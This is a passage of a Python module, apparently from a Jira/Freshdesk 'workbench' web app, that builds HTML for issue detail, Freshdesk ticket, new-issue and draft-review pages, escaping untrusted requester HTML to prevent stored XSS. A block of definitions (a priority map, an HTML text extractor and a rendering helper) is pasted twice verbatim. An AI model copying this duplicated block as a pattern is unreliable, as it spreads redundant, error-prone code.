    grid_fields.append(("Created / Reporter", None, created_value))
    updated_value = dated_who(format_display_datetime(fields.get("updated")), last_changed_by(issue))
    grid_fields.append(("Updated / Who", None, updated_value))
    # Jira's own "Resolved" timestamp (fields.resolutiondate) -- set the
    # moment a resolution is assigned, not merely when the status last
    # changed category (statusCategoryChangeDate can move for other
    # reasons too, e.g. a workflow transition through a Done-category
    # status and back) -- the same field Jira's own issue view itself
    # labels "Resolved". Omitted entirely for an issue that's never been
    # resolved, rather than showing an empty row for the common case.
    resolved_display = format_display_datetime(fields.get("resolutiondate"))
    if resolved_display:
        grid_fields.append(("Resolved / Who", None, dated_who(resolved_display, resolved_by(issue))))
    # The resolution itself (Won't Do, Fixed, Duplicate, ...) -- Jira
    # tracks this separately from the "Resolved" timestamp above (an issue
    # is resolved with a resolution, the date is just when that happened),
    # so both are shown, each omitted for an issue that's never been
    # resolved rather than showing an empty row.
    resolution_display = display_value("resolution")
    if resolution_display:
        grid_fields.append(("Resolution", None, resolution_display))
    grid_html = "".join(
        f'<div class="detail-field{" modified" if field_key in modified_fields else ""}">'
        f"<label>{html.escape(label)}{modified_badge(field_key)}</label>{value}</div>"
        for label, field_key, value in grid_fields
    )
    labels_class = "detail-field-full modified" if "labels" in modified_fields else "detail-field-full"
    labels_html = f'<div class="{labels_class}"><label>Labels{modified_badge("labels")}</label>{cell("labels")}</div>'

    # An Epic's own children (or any issue's, in principle -- this just
    # asks "does anything point at this issue as its parent", not "is this
    # issue itself an Epic") -- shown ahead of Labels since knowing what's
    # actually under this issue matters more than its tags. child_issues
    # does a whole-tree scan (every synced issue's own issue.json+shadow),
    # same cost the CLI's own hierarchy_section already accepts for this.
    children = child_issues(jira_dir, key)
    children_html, children_tail_html, children_editable = _children_grid_html(jira_dir, config, key, issue, children)

    # Read-only "jump to related item" navigation into Freshdesk -- see the
    # cross-source links plan. Only ever renders a link once
    # find_existing_ticket confirms that ticket is actually synced
    # locally; no known-id filtering beforehand (unlike the Jira-key
    # direction) since any number here could plausibly be a real ticket.
    from .freshdesk import find_existing_ticket, freshdesk_dir

    raw_description = fields.get("description")
    description_plain = text_from_adf(raw_description) if isinstance(raw_description, dict) else display_name(raw_description)
    linked_freshdesk_ids = [
        ticket_id
        for ticket_id in linked_freshdesk_ticket_ids(description_plain, comments_text(jira_dir, key, shadow))
        if find_existing_ticket(freshdesk_dir(jira_dir), ticket_id) is not None
    ]
    linked_freshdesk_html = ""
    if linked_freshdesk_ids:
        linked_freshdesk_rows = "".join(
            f'<li><a href="/items/FD-{ticket_id}">FD-{ticket_id}</a></li>' for ticket_id in linked_freshdesk_ids
        )
        linked_freshdesk_html = (
            f'<div class="detail-field-full"><label>Linked Freshdesk tickets</label>'
            f'<ul class="detail-children">{linked_freshdesk_rows}</ul></div>'
        )

    # description_plain, not display_name: an ADF dict would otherwise be
    # serialized to raw JSON on a read-only project's Detail page.
    description_value = description_plain if "description" not in editable_fields else ""
    description_html = (
        _field_editor_html(
            jira_dir,
            config,
            key,
            "description",
            project,
            issue,
            component_field,
            is_component_field_native,
            project_scoped_items,
        )
        if "description" in editable_fields
        else f"<pre>{html.escape(description_value)}</pre>"
    )
    description_class = "detail-description modified" if "description" in modified_fields else "detail-description"

    comment_html = "".join(_comment_row_html(key, row) for row in comment_rows) or "<p>No comments.</p>"
    add_comment_form = f"""
    <form method="post" action="/items/{escaped_key}/comments">
      <textarea name="body" rows="3" style="width: 100%;" placeholder="Add a comment"></textarea>
      <button type="submit">Add comment</button>
    </form>
    """

    flash_banner = ""
    if flash:
        kind = flash_kind or "success"
        flash_banner = f'<p class="flash flash-{html.escape(kind)}">{html.escape(flash)}</p>'

    # Revert/Commit only make sense when there's actually a local shadow to
    # act on -- showing them unconditionally invited clicking "Push to
    # Jira" on an issue with nothing to push. "Commit" (not "Push to
    # Jira") to read as a compact, git-like pair with Revert; the fuller
    # description moves into the tooltip instead of the button label.
    revert_push = ""
    if shadow is not None:
        diff_text = html.escape(render_diff(jira_dir, key))
        revert_push = f"""
        <div class="local-changes-bar">
          <details class="local-diff">
            <summary>Local diff</summary>
            <pre>{diff_text}</pre>
          </details>
          <form method="post" action="/items/{escaped_key}/revert"
            onsubmit="return confirm('Discard all local unpushed changes for {escaped_key}?')">
            <button type="submit" class="btn btn-danger" title="Discard all local unpushed changes for {escaped_key}">Revert</button>
          </form>
          <form method="post" action="/items/{escaped_key}/push"
            onsubmit="return confirm('Push local changes for {escaped_key} to Jira now?') && jiraWbPending(this)">
            <button type="submit" class="btn btn-primary" title="Push local changes for {escaped_key} to Jira">Commit</button>
          </form>
        </div>
        """

    read_only_notice = (
        '<p><em>This project is read-only -- field/status edits are disabled here; comments and push are still available.</em></p>'
        if read_only
        else ""
    )

    # Only emitted when at least one icon-select widget is actually on the
    # page (Type/Priority are editable) -- no point shipping JS a
    # read-only view of this page will never call.
    icon_select_script = ICON_SELECT_SCRIPT if ("type" in editable_fields or "priority" in editable_fields) else ""
    # Same idea for the pill-select widgets (Status/Component/Parent, see
    # _status_pill_form_html/_detail_pill_field_html) -- coexists with
    # ICON_SELECT_SCRIPT above (Type/Priority/Assignee/Labels stay on the
    # older icon-select widget on this page for now, distinct function
    # names on both sides, no conflict).
    pill_select_script = (
        PILL_SELECT_SCRIPT + STATUS_PILL_SCRIPT
        if (
            children_editable
            or "status" in editable_fields
            or component_editable_key in editable_fields
            or "parent" in editable_fields
            or "fixVersions" in editable_fields
        )
        else ""
    )
    push_pending_script = PUSH_PENDING_SCRIPT if shadow is not None else ""
    # PARENT/ITEM when a parent exists (the parent half links to its own
    # Detail page, same href the grid's own Parent row already uses) --
    # otherwise just the item's own key, unchanged.
    title_html = f'<a href="/items/{parent_key}">{parent_key}</a>/{escaped_key}' if parent_key else escaped_key

    body = f"""
    <header>
      <p><a href="/">Back to items</a></p>
      <h1>{title_html}</h1>
      {flash_banner}
      {read_only_notice}
      {revert_push}
    </header>
    <div class="{summary_class}">{summary_html}{modified_badge("summary")}</div>
    <div class="detail-fields">{grid_html}</div>
    {children_html}
    {linked_freshdesk_html}
    {labels_html}
    <h2>Description{modified_badge("description")}</h2>
    <div class="{description_class}">{description_html}</div>
    <h2>Comments</h2>
    {comment_html}
    {add_comment_form}
    {icon_select_script}
    {pill_select_script}
    {push_pending_script}
    {children_tail_html}
    """
    return page(body, title=f"{key} - Jira Workbench", active_nav="items", form_wrapped=False)


_FRESHDESK_PRIORITY_NAMES = {1: "Low", 2: "Medium", 3: "High", 4: "Urgent"}


class _HtmlTextExtractor(HTMLParser):
    """Text content of an HTML fragment, with script/style content dropped
    and block elements turned into line breaks."""

    _SKIP = {"script", "style"}
    _BLOCK = {"br", "p", "div", "li", "tr", "h1", "h2", "h3", "h4", "h5", "h6", "blockquote", "pre"}

    def __init__(self) -> None:
        super().__init__(convert_charrefs=True)
        self.parts: list[str] = []
        self._skip_depth = 0

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        if tag in self._SKIP:
            self._skip_depth += 1
        elif tag in self._BLOCK:
            self.parts.append("\n")

    def handle_endtag(self, tag: str) -> None:
        if tag in self._SKIP:
            self._skip_depth = max(0, self._skip_depth - 1)
        elif tag in self._BLOCK:
            self.parts.append("\n")

    def handle_data(self, data: str) -> None:
        if not self._skip_depth:
            self.parts.append(data)


def _freshdesk_text_html(html_value: Any, text_value: Any) -> str:
    """Freshdesk ticket descriptions and conversation bodies are written by
    requesters outside the organization, so their HTML is untrusted: this
    page shares an origin with the routes that write to Jira, and rendering
    it raw is a stored-XSS path. Render it as escaped plain text instead --
    Freshdesk's own `*_text` field when present, else the HTML reduced to
    its text -- keeping line breaks but no markup."""
    text = str(text_value) if text_value else ""
    if not text and html_value:
        extractor = _HtmlTextExtractor()
        extractor.feed(str(html_value))
        extractor.close()
        text = re.sub(r"\n{3,}", "\n\n", "".join(extractor.parts)).strip()
    return f'<div style="white-space: pre-wrap;">{html.escape(text)}</div>'




_FRESHDESK_PRIORITY_NAMES = {1: "Low", 2: "Medium", 3: "High", 4: "Urgent"}


class _HtmlTextExtractor(HTMLParser):
    """Text content of an HTML fragment, with script/style content dropped
    and block elements turned into line breaks."""

    _SKIP = {"script", "style"}
    _BLOCK = {"br", "p", "div", "li", "tr", "h1", "h2", "h3", "h4", "h5", "h6", "blockquote", "pre"}

    def __init__(self) -> None:
        super().__init__(convert_charrefs=True)
        self.parts: list[str] = []
        self._skip_depth = 0

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        if tag in self._SKIP:
            self._skip_depth += 1
        elif tag in self._BLOCK:
            self.parts.append("\n")

    def handle_endtag(self, tag: str) -> None:
        if tag in self._SKIP:
            self._skip_depth = max(0, self._skip_depth - 1)
        elif tag in self._BLOCK:
            self.parts.append("\n")

    def handle_data(self, data: str) -> None:
        if not self._skip_depth:
            self.parts.append(data)


def _freshdesk_text_html(html_value: Any, text_value: Any) -> str:
    """Freshdesk ticket descriptions and conversation bodies are written by
    requesters outside the organization, so their HTML is untrusted: this
    page shares an origin with the routes that write to Jira, and rendering
    it raw is a stored-XSS path. Render it as escaped plain text instead --
    Freshdesk's own `*_text` field when present, else the HTML reduced to
    its text -- keeping line breaks but no markup."""
    text = str(text_value) if text_value else ""
    if not text and html_value:
        extractor = _HtmlTextExtractor()
        extractor.feed(str(html_value))
        extractor.close()
        text = re.sub(r"\n{3,}", "\n\n", "".join(extractor.parts)).strip()
    return f'<div style="white-space: pre-wrap;">{html.escape(text)}</div>'


def render_freshdesk_detail_page(
    jira_dir: Path,
    config: WorkbenchConfig,
    key: str,
    detail: dict[str, Any],
    *,
    flash: str | None = None,
    flash_kind: str | None = None,
) -> str:
    """A deliberately minimal, read-only Detail page for a Freshdesk
    ticket -- distinct from render_item_detail_page rather than routed
    through it, since that function (format_issue/other_field_rows/etc.)
    assumes Jira's raw fields.* shape throughout. No edit widgets, no
    push/revert -- this source is read-only for this pass (see the
    "Freshdesk as a second source" plan)."""
    from .freshdesk import STATUS_NAMES as FRESHDESK_STATUS_NAMES
    from .freshdesk import freshdesk_dir

    ticket = detail["ticket"]
    escaped_key = html.escape(key)
    base_dir = freshdesk_dir(jira_dir)
    agents_by_id = read_json(base_dir / "agents.json") if (base_dir / "agents.json").exists() else {}
    groups_by_id = read_json(base_dir / "groups.json") if (base_dir / "groups.json").exists() else {}
    status_names = read_json(base_dir / "statuses.json") if (base_dir / "statuses.json").exists() else {}
    if not isinstance(agents_by_id, dict):
        agents_by_id = {}
    if not isinstance(groups_by_id, dict):
        groups_by_id = {}
    if not isinstance(status_names, dict):
        status_names = {}
    group_name = groups_by_id.get(str(ticket.get("group_id")), "") if ticket.get("group_id") else ""
    responder = agents_by_id.get(str(ticket.get("responder_id")), "") if ticket.get("responder_id") else ""
    # Only present when the ticket was synced with ?include=requester (see
    # FreshdeskClient.list_tickets) -- a nested object, not flat ticket
    # fields, so a ticket.json synced before that param existed will just
    # show these two rows blank until the next resync, not crash.
    requester = ticket.get("requester") if isinstance(ticket.get("requester"), dict) else {}
    requester_name = requester.get("name") or ""
    requester_email = requester.get("email") or ""

    def field(label: str, value: Any) -> str:
        text = html.escape(str(value)) if value not in (None, "") else ""
        return f'<div class="detail-field"><label>{html.escape(label)}</label>{text}</div>'

    status_name = status_names.get(str(ticket.get("status"))) or FRESHDESK_STATUS_NAMES.get(
        ticket.get("status"), f"Status {ticket.get('status')}"
    )
    priority_name = _FRESHDESK_PRIORITY_NAMES.get(ticket.get("priority"), "")
    tags = ticket.get("tags") if isinstance(ticket.get("tags"), list) else []
    grid_html = "".join(
        [
            field("Status", status_name),
            field("Priority", priority_name),
            field("Type", ticket.get("type")),
            field("Group", group_name),
            field("Responder", responder),
            field("Requester", requester_name),
            field("Requester email", requester_email),
            field("Updated", ticket.get("updated_at")),
            field("Due by", ticket.get("due_by")),
            field("Tags", ", ".join(str(tag) for tag in tags)),
        ]
    )

    description_html = _freshdesk_text_html(ticket.get("description"), ticket.get("description_text"))

    conversation_rows = "".join(
        f'<li><p><strong>{html.escape(str(conversation.get("updated_at") or conversation.get("created_at") or ""))}'
        f"</strong></p>{_freshdesk_text_html(conversation.get('body'), conversation.get('body_text'))}</li>"
        for conversation in detail["conversations"]
        if isinstance(conversation, dict)
    )
    comment_html = f'<ul class="detail-children">{conversation_rows}</ul>' if conversation_rows else "<p>No conversation yet.</p>"

    # Read-only "jump to related item" navigation -- see the cross-source
    # links plan. known_projects (not a directory scan) is what keeps this
    # from treating a coincidentally similar-shaped id from an unrelated
    # system (this account's own Craft.io idea ids look exactly like a
    # Jira key) as a real link; find_existing_issue below is what keeps it
    # from ever rendering a link to a Jira issue that isn't actually
    # synced locally.
    known_projects = {project.key for project in config.resolved_projects()}
    linked_keys = [
        jira_key
        for jira_key in linked_jira_keys(ticket, detail["conversations"], known_projects)
        if find_existing_issue(jira_dir / "components", jira_key) is not None
    ]
    linked_jira_html = ""
    if linked_keys:
        linked_rows = "".join(
            f'<li><a href="/items/{html.escape(jira_key)}">{html.escape(jira_key)}</a></li>' for jira_key in linked_keys
        )
        linked_jira_html = (
            f'<div class="detail-field-full"><label>Linked Jira issues</label>'
            f'<ul class="detail-children">{linked_rows}</ul></div>'
        )

    flash_banner = ""
    if flash:
        kind = flash_kind or "success"
        flash_banner = f'<p class="flash flash-{html.escape(kind)}">{html.escape(flash)}</p>'

    body = f"""
    <header>
      <p><a href="/">Back to items</a></p>
      <h1>{escaped_key}</h1>
      {flash_banner}
      <p><em>This is a Freshdesk ticket -- read-only in this workbench.</em></p>
    </header>
    <div class="detail-fields">{grid_html}</div>
    {linked_jira_html}
    <h2>Subject</h2>
    <p>{html.escape(str(ticket.get("subject") or ""))}</p>
    <h2>Description</h2>
    <div>{description_html}</div>
    <h2>Conversation</h2>
    {comment_html}
    """
    return page(body, title=f"{key} - Jira Workbench", active_nav="items", form_wrapped=False)


# --- Issue creation (Phase 5) -- mirrors tui/screens/issue_create.py's
# IssueCreateScreen: Type must be picked before any type-specific field
# is even shown (Jira's own create-screen config decides which fields
# apply per type), Status is fixed to "To Do" and never sent (Jira has no
# create-time status field), Summary/Description/Type are required. Since
# the web GUI has no per-request cache the way the TUI's app-level
# `issue_type_fields_cache` does, issue_createmeta is fetched live on
# every GET/POST to this page -- an acceptable cost, since creating an
# issue already requires a live round trip to Jira regardless.

ISSUE_CREATE_FIELD_JIRA_KEYS = {
    "version": "fixVersions",
    "priority": "priority",
    "labels": "labels",
    "assignee": "assignee",
    "reporter": "reporter",
    "parent": "parent",
}


def _issue_create_visible_fields(create_fields: dict[str, Any], component_field: str) -> list[str]:
    visible = ["component"] if component_field in create_fields else []
    visible.extend(key for key, jira_key in ISSUE_CREATE_FIELD_JIRA_KEYS.items() if jira_key in create_fields)
    return visible


def _issue_create_field_required(create_fields: dict[str, Any], jira_key: str) -> bool:
    # Jira's own createmeta marks a field required per issue type -- e.g.
    # a project can require Priority or a custom "component" field on one
    # issue type and not another. Type/Summary/Description are hardcoded
    # required regardless of this (mirrors the TUI's own IssueCreateScreen,
    # which never even offers a way to leave those blank).
    meta = create_fields.get(jira_key)
    return bool(isinstance(meta, dict) and meta.get("required"))


def _new_issue_select(name: str, options: list[str], current: str, *, required: bool = False) -> str:
    display_options = list(options)
    if current not in display_options:
        display_options = [current, *display_options]
    if required and not current:
        # A required field must not default to a real selected value the
        # user never actually chose -- drop the blank "current" entry just
        # added above and show an explicit unselected placeholder instead,
        # so the browser's own <select required> validation has an actual
        # empty state to catch on submit.
        display_options = [option for option in display_options if option]
    options_html = "".join(
        f'<option value="{html.escape(option)}"{" selected" if option == current else ""}>{html.escape(option)}</option>'
        for option in display_options
    )
    if required and not current:
        options_html = '<option value="" disabled selected>(choose one)</option>' + options_html
    return f'<select name="{name}"{" required" if required else ""}>{options_html}</select>'


def _parent_option_tags(options: list[str], current: str) -> str:
    # parent_options() returns "Type: KEY summary" labels -- shown here
    # with the type's emoji instead of the word (a native <option> can't
    # render arbitrary markup, only plain text, but an emoji character
    # works fine) -- and the select submits the bare key (what
    # build_create_fields/encode_edit_value expect), not the full label,
    # unlike every other field where the option's value and display text
    # are the same string.
    option_html = [f'<option value="(none)"{" selected" if current in ("", "(none)") else ""}>(none)</option>']
    seen_keys = set()
    for option in options:
        if option == "(none)":
            continue
        key = issue_key_from_text(option) or option.split(" ", 1)[0]
        seen_keys.add(key)
        type_part, _, rest = option.partition(":")
        emoji = TYPE_EMOJI.get(type_part.strip().lower(), DEFAULT_TYPE_EMOJI)
        label = f"{emoji} {rest.strip()}".strip() or option
        selected = " selected" if key == current else ""
        option_html.append(f'<option value="{html.escape(key)}"{selected}>{html.escape(label)}</option>')
    # The issue's actual current parent might not be among the selectable
    # candidates (e.g. it was never independently synced as its own
    # top-level issue) -- rather than silently falling back to "(none)"
    # and misrepresenting the real value, show it plainly, same safety net
    # _select_editor_html gives every other single-value field.
    if current and current not in seen_keys and current != "(none)":
        option_html.append(f'<option value="{html.escape(current)}" selected>{html.escape(current)}</option>')
    return "".join(option_html)


def _parent_select(options: list[str], current: str) -> str:
    """Bare <select> (no wrapping <form>) for the New Issue page, where
    every field lives in one shared form submitted by a single button."""
    return f'<select name="parent">{_parent_option_tags(options, current)}</select>'


def _parent_pill_options(options: list[str]) -> tuple[list[str], dict[str, str]]:
    """parent_options()/selectable_field_options() return "Type: KEY
    summary" display strings with no separate machine value at all -- the
    pill-select widget needs the two split apart: a bare issue key as the
    real value (what build_create_fields/encode_edit_value expect on
    submit, matching _parent_option_tags' own native-<option> value), and
    the type's emoji + summary as the displayed label (see _pill_html's
    own `label` override) -- Parent is the one field migrated to this
    widget so far where the submitted value and the shown text were never
    the same string. A leading "" value represents "no parent" (rendered
    as "(none)" by the widget's own empty-label fallback, same convention
    every other single-select pill field already uses)."""
    values: list[str] = [""]
    labels: dict[str, str] = {}
    seen_keys: set[str] = set()
    for option in options:
        if option == "(none)":
            continue
        key = issue_key_from_text(option) or option.split(" ", 1)[0]
        if key in seen_keys:
            continue
        seen_keys.add(key)
        type_part, _, rest = option.partition(":")
        emoji = TYPE_EMOJI.get(type_part.strip().lower(), DEFAULT_TYPE_EMOJI)
        labels[key] = f"{emoji} {rest.strip()}".strip() or option
        values.append(key)
    return values, labels


def _detail_pill_field_html(
    action: str,
    field: str,
    options: list[str],
    current: str,
    template_id: str,
    *,
    pill_icon_html: Callable[[str], str] | None = None,
    label_map: dict[str, str] | None = None,
    placeholder: str = "(none)",
) -> str:
    """A Detail-page single-select field using the same unified pill-select
    widget the Items list uses (see _pill_select_row_trigger_html) --
    there's only ever one item on this page, so its own <template> is
    embedded inline right alongside the widget instead of being deduped/
    shared across rows the way the Items list's ensure_pill_template
    registry does."""
    template_html = _pill_select_options_template_html(template_id, options, single=True, label_map=label_map)
    widget_html = _pill_select_row_trigger_html(
        action,
        field,
        [current] if current else [],
        template_id,
        single=True,
        pill_icon_html=pill_icon_html,
        pill_label=(lambda value: (label_map or {}).get(value, value)) if label_map else None,
        placeholder=placeholder,
    )
    return template_html + widget_html


def _detail_pill_multi_field_html(
    action: str, field: str, current: list[str], template_id: str, *, groups: list[tuple[str, list[str]]]
) -> str:
    """Detail-page multi-select field using the same unified pill-select
    widget the Items list uses -- see _detail_pill_field_html for the
    single-select case this mirrors. `groups` (Fix Versions is the only
    field that needs this so far, see fix_version_groups) renders
    Released/Unreleased section headers, matching Jira's own Fix Version
    dropdown look -- and, just as importantly, matching the Items list's
    own fixVersion widget exactly, instead of the two pages showing
    different option sets via two different mechanisms."""
    flattened = [name for _, names in groups for name in names]
    template_html = _pill_select_options_template_html(template_id, flattened, single=False, groups=groups)
    widget_html = _pill_select_row_trigger_html(action, field, current, template_id, single=False)
    return template_html + widget_html


def _strip_sentinel(value: str, sentinel: str) -> str:
    stripped = value.strip()
    return "" if stripped == sentinel else stripped


def _list_url_matches_item(jira_dir: Path, config: WorkbenchConfig, list_url: str, key: str) -> bool:
    """Whether `key` would actually show up if you navigated to `list_url`
    (the Items list URL a New Issue form's return_to points back at) --
    re-applies the exact same field_filters/pattern/active/board/board_scope
    filter_items already uses for a normal page load. Used right after
    creating an issue to decide whether the redirect back to the list needs
    a plain "created" flash or a "created, but you can't see it from here"
    warning -- a filter that excludes the type/project/component you just
    picked is a completely ordinary thing to have active, not a bug, so
    this doesn't try to change the filter, just flags the mismatch."""
    params = parse_qs(urlparse(list_url).query)

    def first(name: str, default: str = "") -> str:
        values = params.get(name)
        return values[0] if values else default

    field_filters = {
        field: values
        for field, values in (
            ("project", params.get("project", [])),
            ("status", params.get("status", [])),
            ("component", params.get("component", [])),
            ("fixVersion", params.get("fixVersion", [])),
            ("assignee", params.get("assignee", [])),
        )
        if values
    }
    try:
        base = all_items(jira_dir, config)
    except ViewError:
        return True
    filtered = filter_items(
        base,
        field_filters=field_filters,
        pattern=first("pattern") or None,
        active=first("active") == "1",
        board=first("board") or None,
        board_scope=first("board_scope") or None,
    )
    return any(item.get("key") == key for item in filtered)


def render_issue_create_unavailable_page(project: str, reason: str) -> str:
    body = f"""
    <header><p><a href="/">Back to items</a></p><h1>New issue in {html.escape(project)}</h1></header>
    <p class="flash flash-error">Cannot create an issue here: {html.escape(reason)}</p>
    """
    return page(body, title="New issue - Jira Workbench", active_nav="items")


def _issue_create_field_label(label: str, *, required: bool) -> str:
    marker = ' <span style="color: #dc2626" title="Required">*</span>' if required else ""
    return f"{html.escape(label)}{marker}"


def render_issue_create_page(
    jira_dir: Path,
    config: WorkbenchConfig,
    project: str,
    type_fields: dict[str, dict[str, Any]],
    component_field: str,
    query: dict[str, Any],
    default_reporter: str,
    *,
    flash: str | None = None,
    flash_kind: str | None = None,
) -> str:
    def value(field_name: str) -> str:
        return str(query.get(field_name) or "")

    selected_type = value("type")
    create_fields = type_fields.get(selected_type, {})
    visible = _issue_create_visible_fields(create_fields, component_field) if selected_type else []

    _project_scoped_items_cache: list[dict[str, Any]] | None = None

    def project_scoped_items() -> list[dict[str, Any]]:
        # Manifest-based (all_items), not observed_field_options' own
        # local_issues() full-directory-of-every-project scan -- an
        # assignee/etc list for "New issue in SAT" must only ever offer
        # SAT's own people, matching the same per-project scoping the
        # Detail page and Items list already apply to their own editors.
        # Cached (called once each for Component/Priority/Assignee/Labels
        # below) so a single page render loads and enriches the manifest
        # only once, not up to four times.
        nonlocal _project_scoped_items_cache
        if _project_scoped_items_cache is None:
            try:
                base = all_items(jira_dir, config)
            except ViewError:
                base = []
            project_lower = project.strip().lower()
            _project_scoped_items_cache = [
                item for item in base if str(item.get("project") or "").strip().lower() == project_lower
            ]
        return _project_scoped_items_cache

    # Type/Priority reuse the same icon-select widget the Detail page and
    # Items list already use (jiraWbIconSelectBare -- the <form>-less
    # variant, since every field here shares one page-level form). Type
    # always auto-submits the whole form on selection to reveal that
    # type's own fields, matching its previous plain-<select> behavior;
    # Priority has no such dependency, so picking one just updates the
    # trigger in place until Create is actually clicked.
    type_field_html = _icon_select_bare_html(
        "type", sorted(type_fields), selected_type, TYPE_ICONS_SVG, DEFAULT_TYPE_ICON_SVG, auto_submit=True, required=True
    )

    if query.get("fixed_type"):
        type_field_html = (
            f'<input type="hidden" name="type" value="{html.escape(selected_type)}">'
            f'{html.escape(selected_type)}'
        )

    grid_fields = [
        ("Type", type_field_html, True),
        ("Status", "To Do <em>(fixed -- new issues always start at the workflow's initial status)</em>", False),
    ]

    if "component" in visible:
        options = _active_component_options(jira_dir, project, component_field, project_scoped_items())
        component_required = _issue_create_field_required(create_fields, component_field)
        current = value("component")
        if not component_required:
            options = ["(none)", *options]
            current = current or "(none)"
        grid_fields.append(("Component", _new_issue_select("component", options, current, required=component_required), component_required))
    if "version" in visible:
        options = version_options(
            jira_dir,
            project=project,
            component=value("component") or None,
            version_filters_by_component=config.version_filters_by_component,
        )
        version_required = _issue_create_field_required(create_fields, "fixVersions")
        current = value("version")
        if not version_required:
            current = current or "(none)"
        grid_fields.append(("Fix version", _new_issue_select("version", options, current, required=version_required), version_required))
    if "priority" in visible:
        options = _project_scoped_priority_options(project_scoped_items())
        priority_required = _issue_create_field_required(create_fields, "priority")
        grid_fields.append(
            (
                "Priority",
                _icon_select_bare_html(
                    "priority",
                    options,
                    value("priority"),
                    PRIORITY_ICONS_SVG,
                    DEFAULT_TYPE_ICON_SVG,
                    empty_icon_html=NO_PRIORITY_ICON_HTML,
                    required=priority_required,
                ),
                priority_required,
            )
        )
    if "assignee" in visible:
        options = ["(unassigned)", *_active_assignee_options(jira_dir, config, project, project_scoped_items())]
        assignee_required = _issue_create_field_required(create_fields, "assignee")
        current = value("assignee")
        if not assignee_required:
            current = current or "(unassigned)"
        grid_fields.append(("Assignee", _new_issue_select("assignee", options, current, required=assignee_required), assignee_required))
    if "reporter" in visible:
        options = observed_field_options(jira_dir, "reporter")
        reporter_options = (
            [default_reporter, *(o for o in options if o != default_reporter)] if default_reporter else options
        )
        reporter_required = _issue_create_field_required(create_fields, "reporter")
        grid_fields.append(
            (
                "Reporter",
                _new_issue_select(
                    "reporter", reporter_options, value("reporter") or default_reporter, required=reporter_required
                ),
                reporter_required,
            )
        )
    if "parent" in visible:
        grid_fields.append(("Parent", _parent_select(parent_options(jira_dir), value("parent") or "(none)"), False))

    grid_html = "".join(
        f'<div class="detail-field"><label>{_issue_create_field_label(label, required=required)}</label>{cell}</div>'
        for label, cell, required in grid_fields
    )

    labels_html = ""
    if "labels" in visible:
        # label_counts (not label_options' own local_issues() scan of
        # every project) is the manifest-based, multi-value-aware
        # counterpart _project_scoped_options can't cover on its own.
        options = [label for label, _ in label_counts(project_scoped_items())]
        labels_html = (
            '<div class="detail-field-full"><label>Labels</label>'
            f'{_tag_input_bare_html("labels", options, comma_parts(value("labels")))}</div>'
        )

    flash_banner = ""
    if flash:
        kind = flash_kind or "success"
        flash_banner = f'<p class="flash flash-{html.escape(kind)}">{html.escape(flash)}</p>'

    epic_field = f'<input type="hidden" name="epic" value="{html.escape(value("epic"))}">' if value("epic") else ""
    # Carries the Items list URL this New Issue form was opened from (see
    # render_items_page's new_issue_href) through every Type-change reload
    # and the final Create submit, so post_new_issue can send the user
    # back to that exact list view instead of always landing on the new
    # issue's own Detail page.
    return_to_field = (
        f'<input type="hidden" name="return_to" value="{html.escape(value("return_to"))}">' if value("return_to") else ""
    )
    # board/target_scope carry the section you clicked "+" from (see
    # render_items_page's per-section new-issue links) through every
    # Type-change reload and the final Create submit -- post_new_issue uses
    # them to move the newly created issue into that exact section right
    # after creating it, so "create from Backlog" actually lands in
    # Backlog instead of wherever Jira's own default happens to put it.
    board_value = value("board")
    target_scope_value = value("target_scope")
    board_scope_fields = ""
    scope_notice = ""
    if board_value and target_scope_value:
        board_scope_fields = (
            f'<input type="hidden" name="board" value="{html.escape(board_value)}">'
            f'<input type="hidden" name="target_scope" value="{html.escape(target_scope_value)}">'
        )
        scope_label = "Active" if target_scope_value == "active" else "Backlog"
        scope_notice = (
            f'<p><em>Will be created in: {html.escape(scope_label)} of {html.escape(board_value)}</em></p>'
            '<p>Saving as a draft keeps this board placement for the later push.</p>'
        )

    body = f"""
    <header>
      <p><a href="/">Back to items</a></p>
      <h1>New issue in {html.escape(project)}</h1>
      {scope_notice}
      {flash_banner}
    </header>
    <div class="detail-summary">
      <input type="text" name="summary" value="{html.escape(value("summary"))}" placeholder="Summary" required style="width: 100%;">
    </div>
    <div class="detail-fields">{grid_html}</div>
    {labels_html}
    <h2>Description</h2>
    <div class="detail-description">
      <textarea name="description" rows="6" required style="width: 100%;">{html.escape(value("description"))}</textarea>
    </div>
    {epic_field}
    {return_to_field}
    {board_scope_fields}
    <input type="hidden" name="project" value="{html.escape(project)}">
    <button type="submit" formmethod="post" formaction="/items/new" onclick="return jiraWbValidateRequired(this.form)"
      title="Selecting a Type reloads the form to show that type's own fields; this button actually creates the issue">
      Create issue
    </button>
    <button type="submit" formmethod="post" formaction="/items/new" name="action" value="draft"
      onclick="return jiraWbValidateRequired(this.form)"
      title="Stage it locally as DRAFT-n instead: nothing is sent to Jira until you review and push">
      Save as draft
    </button>
    {ICON_SELECT_SCRIPT}
    """
    return page(body, title="New issue - Jira Workbench", active_nav="items")


_DRAFT_REVIEW_FIELDS = (
    ("type", "Type"),
    ("parent", "Parent"),
    ("component", "Component"),
    ("priority", "Priority"),
    ("fixVersion", "Fix version"),
    ("labels", "Labels"),
    ("assignee", "Assignee"),
)


def _description_correction_review_html(correction: dict[str, Any]) -> str:
    rows = []
    for field, label in (
        ("description", "Last confirmed description"),
        ("attemptedDescription", "Last attempted description"),
        ("resolvedDescription", "Description to send"),
    ):
        if field in correction:
            rows.append(
                f"<tr><th>{label}</th><td><pre>{html.escape(str(correction[field]))}</pre></td></tr>"
            )
    key = html.escape(str(correction["key"]))
    return (
        f'<details class="local-diff" open><summary>{key}: Pending description correction</summary>'
        '<p>This issue is already created. Push retries its description correction.</p>'
        f'<table class="draft-fields">{"".join(rows)}</table></details>'
    )


def _draft_review_html(draft: dict[str, Any], return_to: str) -> str:
    """A draft on the push-review page: every field is new, so it's a plain
    field list rather than a before/after diff, plus a Discard button."""
    key = str(draft.get("key") or "")
    fields = as_dict(draft.get("fields"))
    rows = []
    for field, label in _DRAFT_REVIEW_FIELDS:
        value = fields.get(field)
        if value in (None, "", []):
            continue
        text = ", ".join(value) if isinstance(value, list) else str(value)
        rows.append(f"<tr><th>{html.escape(label)}</th><td>{html.escape(text)}</td></tr>")
    placement = as_dict(draft.get("placement"))
    if placement:
        text = f"Board {placement.get('boardId')}: {placement.get('scope')}"
        rows.append(f"<tr><th>Board placement</th><td>{html.escape(text)}</td></tr>")
    description = str(fields.get("description") or "")
    description_html = f"<pre>{html.escape(description)}</pre>" if description else ""
